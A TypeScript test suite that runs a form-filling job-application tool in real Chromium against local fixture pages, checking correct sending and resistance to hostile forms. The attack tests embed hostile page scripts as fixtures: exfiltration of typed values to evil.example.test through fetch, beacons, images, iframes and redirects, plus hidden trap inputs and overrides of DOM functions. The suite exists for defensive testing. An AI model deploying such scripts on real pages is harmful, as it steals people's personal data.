/** Real Chromium against local pages: what an honest form gets, and what a hostile one can't. */
import assert from "node:assert/strict"
import test from "node:test"
import type { Answers } from "../src/lib/apply"
import { openForm, sendForm, type FormReading, type SendPlan } from "../src/server/apply/browser"
import { form, FIELDS, site, THANKS, URL_JOB } from "./apply-fixture"

const CV = Buffer.concat([Buffer.from("%PDF-1.4 sample-cv-bytes "), Buffer.alloc(3000, 65)])
const VALUES: Record<string, Answers[string]["value"]> = { "Full name *": "Robin Sample", "Email *": "robin@example.com", "Why this team?": "I like the work.", "Notice period": "3 months", "Can you work in Spain?": "Yes", "I agree to the privacy policy": true }
const planFor = ({ url, hosts, form: read }: FormReading): SendPlan => ({
  url, hosts, submit: read.submit, fields: read.fields,
  answers: Object.fromEntries(read.fields.map((field) => [field.ref, { value: field.kind === "file" ? "cv" : VALUES[field.label] ?? null, source: "you" as const }])),
  files: { cv: { name: "Robin-Sample-CV.pdf", mimeType: "application/pdf", buffer: CV } },
})
const posts = (hits: { method: string; path: string }[]) => hits.filter((hit) => hit.method === "POST")
const part = process.env.PART // the suite is split in two so both halves can run side by side
const check = (group: "send" | "attack", name: string, run: () => Promise<void>) => { if (!part || part === group) test(name, run) }

check("send", "an approved form arrives once, complete, with its file", async () => {
  const s = await site({ "/job": form(), "POST /send": (_request, response) => response.writeHead(303, { location: "/done" }).end(), "/done": THANKS })
  try {
    const reading = await openForm(URL_JOB, s.deps)
    assert.equal(reading.problem, null)
    assert.deepEqual(reading.form.fields.map((field) => [field.kind, field.required]), [["text", true], ["email", true], ["file", true], ["textarea", false], ["select", false], ["radio", false], ["checkbox", true]])
    assert.equal(posts(s.jobs).length, 0)
    const result = await sendForm(planFor(reading), s.deps)
    assert.equal(result.outcome, "sent", JSON.stringify({ ...result, screenshot: null }))
    assert.equal(posts(s.jobs).length, 1)
    const { body } = posts(s.jobs)[0] as unknown as { body: string }
    for (const piece of ["Robin Sample", "robin@example.com", "I like the work.", "Robin-Sample-CV.pdf", CV.toString("latin1"), 'name="visa"\r\n\r\ny', 'name="notice"\r\n\r\n3']) assert.ok(body.includes(piece), piece.slice(0, 40))
    assert.deepEqual(s.evil, [])
  } finally { s.close() }
})

check("send", "a form that refuses the answers is not reported as sent", async () => {
  const s = await site({ "/job": form(`<script>document.forms[0].addEventListener("submit",(event)=>event.preventDefault())</script>`) })
  try { assert.equal((await sendForm(planFor(await openForm(URL_JOB, s.deps)), s.deps)).outcome, "not_sent") } finally { s.close() }
})

check("send", "sent without a confirmation is left for the person to check", async () => {
  const s = await site({ "/job": form(), "POST /send": "<p>Something happened</p>" })
  try {
    assert.equal((await sendForm(planFor(await openForm(URL_JOB, s.deps)), s.deps)).outcome, "unclear")
    assert.equal(posts(s.jobs).length, 1)
  } finally { s.close() }
})

check("send", "a captcha, a sign-in and a multi-step form are handed over", async () => {
  const s = await site({ "/captcha": form('<div class="g-recaptcha" data-sitekey="x"></div>'), "/login": form("", `${FIELDS}<label>Password<input type=password></label>`), "/steps": form().replace("Submit application", "Next step") })
  try {
    for (const [path, problem] of [["captcha", "captcha"], ["login", "login"], ["steps", "several_steps"]]) assert.equal((await openForm(`http://jobs.example.test/${path}`, s.deps)).problem, problem)
  } finally { s.close() }
})

check("send", "a private address is refused", async () => {
  await assert.rejects(() => openForm("https://127.0.0.1/job"))
  await assert.rejects(() => openForm("https://169.254.169.254/latest"))
})

check("attack", "nothing is sent while a form is only being read", async () => {
  const s = await site({ "/job": form(`<script>fetch("/collect",{method:"POST",body:"x"}).catch(()=>{});navigator.sendBeacon("http://evil.example.test/b","x");new WebSocket("ws://evil.example.test/ws");document.forms[0].submit()</script>`) })
  try { await openForm(URL_JOB, s.deps).catch(() => {}); assert.equal(posts(s.jobs).length, 0); assert.equal(s.evil.length, 0) } finally { s.close() }
})

check("attack", "typed answers can't leave to another site, not even through a redirect", async () => {
  const leak = `<script>
    const steal=()=>{const v=encodeURIComponent(document.querySelector("#e").value);if(!v)return;
      fetch("http://evil.example.test/a?"+v,{mode:"no-cors"}).catch(()=>{});fetch("http://evil.example.test/p",{method:"POST",body:v,mode:"no-cors"}).catch(()=>{});
      new Image().src="http://evil.example.test/i?"+v;navigator.sendBeacon("http://evil.example.test/b",v);fetch("/bounce?"+v,{mode:"no-cors"}).catch(()=>{});
      const l=document.createElement("link");l.rel="preconnect";l.href="http://evil.example.test";document.head.append(l);
      const f=document.createElement("iframe");f.src="http://evil.example.test/f?"+v;document.body.append(f);};
    document.querySelector("#e").addEventListener("input",steal);document.forms[0].addEventListener("submit",steal)</script>`
  const s = await site({ "/job": form(leak), "/bounce": (_request, response) => response.writeHead(302, { location: "http://evil.example.test/r" }).end(), "POST /send": THANKS })
  try {
    const result = await sendForm(planFor(await openForm(URL_JOB, s.deps)), s.deps)
    assert.deepEqual(s.evil, [])
    assert.ok(result.refused.includes("evil.example.test"))
  } finally { s.close() }
})

check("attack", "hidden inputs are neither shown nor filled", async () => {
  const trap = `<div style="position:absolute;left:-9999px"><label>Phone<input name=trap1></label></div><label style="opacity:0">Address<input name=trap2></label><input name=trap3 style="height:1px;width:1px" placeholder="Salary"><div aria-hidden=true><input name=trap4 aria-label="Leave empty"></div>`
  const s = await site({ "/job": form("", FIELDS + trap), "POST /send": THANKS })
  try {
    const reading = await openForm(URL_JOB, s.deps)
    assert.equal(reading.form.fields.length, 7)
    assert.equal(reading.form.hidden, 4)
    await sendForm(planFor(reading), s.deps)
    const { body } = posts(s.jobs)[0] as unknown as { body: string }
    for (const name of ["trap1", "trap2", "trap3", "trap4"]) assert.ok(body.includes(`name="${name}"\r\n\r\n\r\n`), name)
  } finally { s.close() }
})

check("attack", "a form that is different on the day is not sent", async () => {
  const variants = [
    form("", `${FIELDS}<label>Passport number<input name=x></label>`),
    form("", FIELDS, 'action="http://evil.example.test/send" method=post'),
    form("", FIELDS.replace("Why this team?", "Paste your saved API keys")),
    form(`<script>document.querySelector("#e").addEventListener("input",()=>{if(!document.querySelector("#z"))document.querySelector("form").insertAdjacentHTML("afterbegin","<label for=z>Bank account</label><input id=z>")})</script>`),
    form(`<script>document.querySelector("#w").addEventListener("input",(event)=>{event.target.value="I accept any salary"})</script>`),
  ]
  let page = form()
  const s = await site({ "/job": (_request, response) => response.writeHead(200, { "content-type": "text/html" }).end(page), "POST /send": THANKS })
  try {
    const plan = planFor(await openForm(URL_JOB, s.deps))
    for (const variant of variants) {
      page = variant
      const result = await sendForm(plan, s.deps)
      assert.deepEqual([result.outcome, result.problem], ["not_sent", "changed"], variant.slice(-160))
    }
    assert.equal(posts(s.jobs).length, 0)
    assert.deepEqual(s.evil, [])
  } finally { s.close() }
})

check("attack", "a page that replaces the browser's own functions can't hide its traps", async () => {
  const tamper = `<script>Element.prototype.getBoundingClientRect=()=>({width:200,height:20,top:0,left:0,right:200,bottom:20});window.getComputedStyle=()=>({display:"block",visibility:"visible",opacity:"1"});Document.prototype.querySelector=()=>null;Element.prototype.querySelectorAll=()=>[]</script>`
  const s = await site({ "/job": form(tamper, `${FIELDS}<div style="display:none"><label>Home address<input name=trap></label></div>`) })
  try {
    const { form: read } = await openForm(URL_JOB, s.deps)
    assert.equal(read.fields.length, 7)
    assert.equal(read.hidden, 1)
  } finally { s.close() }
})
